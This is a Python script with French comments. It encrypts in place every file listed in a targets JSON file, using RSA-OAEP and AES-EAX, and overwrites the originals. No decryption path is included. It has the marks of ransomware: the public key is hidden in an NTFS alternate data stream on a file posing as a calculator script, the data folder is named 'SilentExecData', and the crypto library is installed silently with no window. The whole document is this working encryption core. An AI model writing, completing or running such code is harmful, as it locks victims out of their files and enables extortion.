import sys
import subprocess
import os
import json

# Signature (magic bytes) pour reconnaître les fichiers chiffrés
MAGIC = b"MYENC1"

# Chemin vers le fichier principal et l'ADS qui contient la clé publique
ADS_PATH = r"C:\Users\test\Desktop\calculatrice\cryptage.py:pubkey"

# Chemin vers le fichier JSON contenant la liste des fichiers à chiffrer
JSON_PATH = r"C:\SilentExecData\targets.json"

# Longueurs fixes (adapter RSA_KEY_LEN à la taille de ta clé publique)
RSA_KEY_LEN = 256   # 2048 bits -> 256 octets
NONCE_LEN = 16      # EAX par défaut
TAG_LEN = 16        # EAX par défaut


def read_public_key_from_ads(ads_path: str) -> bytes:
    """Lit la clé publique depuis un flux de données alternatif (ADS)."""
    try:
        with open(ads_path, "rb") as f:
            return f.read()
    except FileNotFoundError:
        raise FileNotFoundError(f"Le flux de données alternatif {ads_path} est introuvable.")


def ensure_pycryptodome():
    """Installer pycryptodome si nécessaire."""
    try:
        from Crypto.PublicKey import RSA  # noqa
        from Crypto.Cipher import AES     # noqa
        return
    except ImportError:
        pass

    creationflags = 0
    if os.name == "nt":
        creationflags = subprocess.CREATE_NO_WINDOW

    subprocess.check_call(
        [sys.executable, "-m", "pip", "install", "pycryptodome", "--quiet"],
        creationflags=creationflags
    )


def is_already_encrypted(path: str) -> bool:
    """Vérifie si le fichier commence par MAGIC."""
    try:
        with open(path, "rb") as f:
            prefix = f.read(len(MAGIC))
        return prefix == MAGIC
    except FileNotFoundError:
        return False


def encrypt_in_place(path: str) -> None:
    """Chiffre le fichier en place avec RSA-OAEP + AES-EAX."""
    ensure_pycryptodome()
    from Crypto.PublicKey import RSA
    from Crypto.Cipher import AES, PKCS1_OAEP
    from Crypto.Random import get_random_bytes

    if is_already_encrypted(path):
        raise ValueError("Fichier déjà chiffré")

    # Lire les données du fichier
    with open(path, "rb") as f:
        data = f.read()

    # Lire la clé publique depuis l'ADS (PEM complet dans l'ADS)
    pub_pem = read_public_key_from_ads(ADS_PATH)

    # Importer la clé publique RSA
    public_key = RSA.import_key(pub_pem)

    # Clé de session AES (128 bits)
    session_key = get_random_bytes(16)

    # Chiffrer la clé de session avec RSA-OAEP
    cipher_rsa = PKCS1_OAEP.new(public_key)
    enc_session_key = cipher_rsa.encrypt(session_key)

    # Chiffrer les données avec AES.EAX
    cipher_aes = AES.new(session_key, AES.MODE_EAX)
    ciphertext, tag = cipher_aes.encrypt_and_digest(data)

    # Format final : MAGIC | enc_session_key | nonce | tag | ciphertext
    with open(path, "wb") as f:
        f.write(MAGIC)
        f.write(enc_session_key)
        f.write(cipher_aes.nonce)
        f.write(tag)
        f.write(ciphertext)


def encrypt_from_json(json_path: str) -> None:
    """Lit un JSON 'files': [chemins...] et chiffre chaque fichier listé."""
    with open(json_path, "r", encoding="utf-8") as f:
        data = json.load(f)  # parse le JSON en dict Python.[web:68][web:69][web:72]

    files = data.get("files", [])
    if not isinstance(files, list):
        raise ValueError("Le champ 'files' doit être une liste de chemins (strings).")

    for path in files:
        if not isinstance(path, str):
            print(f"[AVERTISSEMENT] Entrée non valide ignorée : {path!r}")
            continue

        try:
            print(f"Chiffrement de : {path}")
            encrypt_in_place(path)
        except FileNotFoundError:
            print(f"[AVERTISSEMENT] Fichier introuvable : {path}")
        except ValueError as e:
            # ex: "Fichier déjà chiffré"
            print(f"[INFO] {path} : {e}")


if __name__ == "__main__":
    # Lance le chiffrement pour tous les fichiers listés dans targets.json
    encrypt_from_json(JSON_PATH)
